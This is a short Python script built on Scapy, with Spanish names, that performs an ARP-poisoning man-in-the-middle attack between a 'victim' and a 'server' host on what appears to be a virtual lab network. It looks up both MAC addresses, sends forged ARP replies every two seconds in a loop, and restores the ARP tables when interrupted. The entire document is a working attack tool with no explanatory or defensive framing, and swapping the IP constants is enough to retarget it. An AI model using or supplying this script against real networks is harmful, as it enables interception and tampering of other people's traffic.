#!/usr/bin/env python3
from scapy.all import ARP, Ether, srp, send
import time, sys

IFACE    = "enp0s3"
VICTIMA  = "192.168.56.110"
SERVIDOR = "192.168.56.111"

def obtener_mac(ip):
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip),
                 timeout=3, retry=2, verbose=0, iface=IFACE)
    for _, r in ans:
        return r.hwsrc
    return None

mac_v = obtener_mac(VICTIMA)
mac_s = obtener_mac(SERVIDOR)
if not mac_v or not mac_s:
    print("[!] No obtuve alguna MAC. Revisa IPs/interfaz.")
    sys.exit(1)
print(f"[*] MAC victima  {VICTIMA} = {mac_v}")
print(f"[*] MAC servidor {SERVIDOR} = {mac_s}")

def envenenar():
    send(ARP(op=2, pdst=VICTIMA,  hwdst=mac_v, psrc=SERVIDOR), verbose=0)
    send(ARP(op=2, pdst=SERVIDOR, hwdst=mac_s, psrc=VICTIMA),  verbose=0)

def restaurar():
    send(ARP(op=2, pdst=VICTIMA,  hwdst=mac_v, psrc=SERVIDOR, hwsrc=mac_s), count=5, verbose=0)
    send(ARP(op=2, pdst=SERVIDOR, hwdst=mac_s, psrc=VICTIMA,  hwsrc=mac_v), count=5, verbose=0)

print("[*] Envenenando ARP... (Ctrl+C para detener y restaurar)")
try:
    while True:
        envenenar()
        time.sleep(2)
except KeyboardInterrupt:
    print("\n[*] Restaurando tablas ARP...")
    restaurar()
    print("[*] Listo.")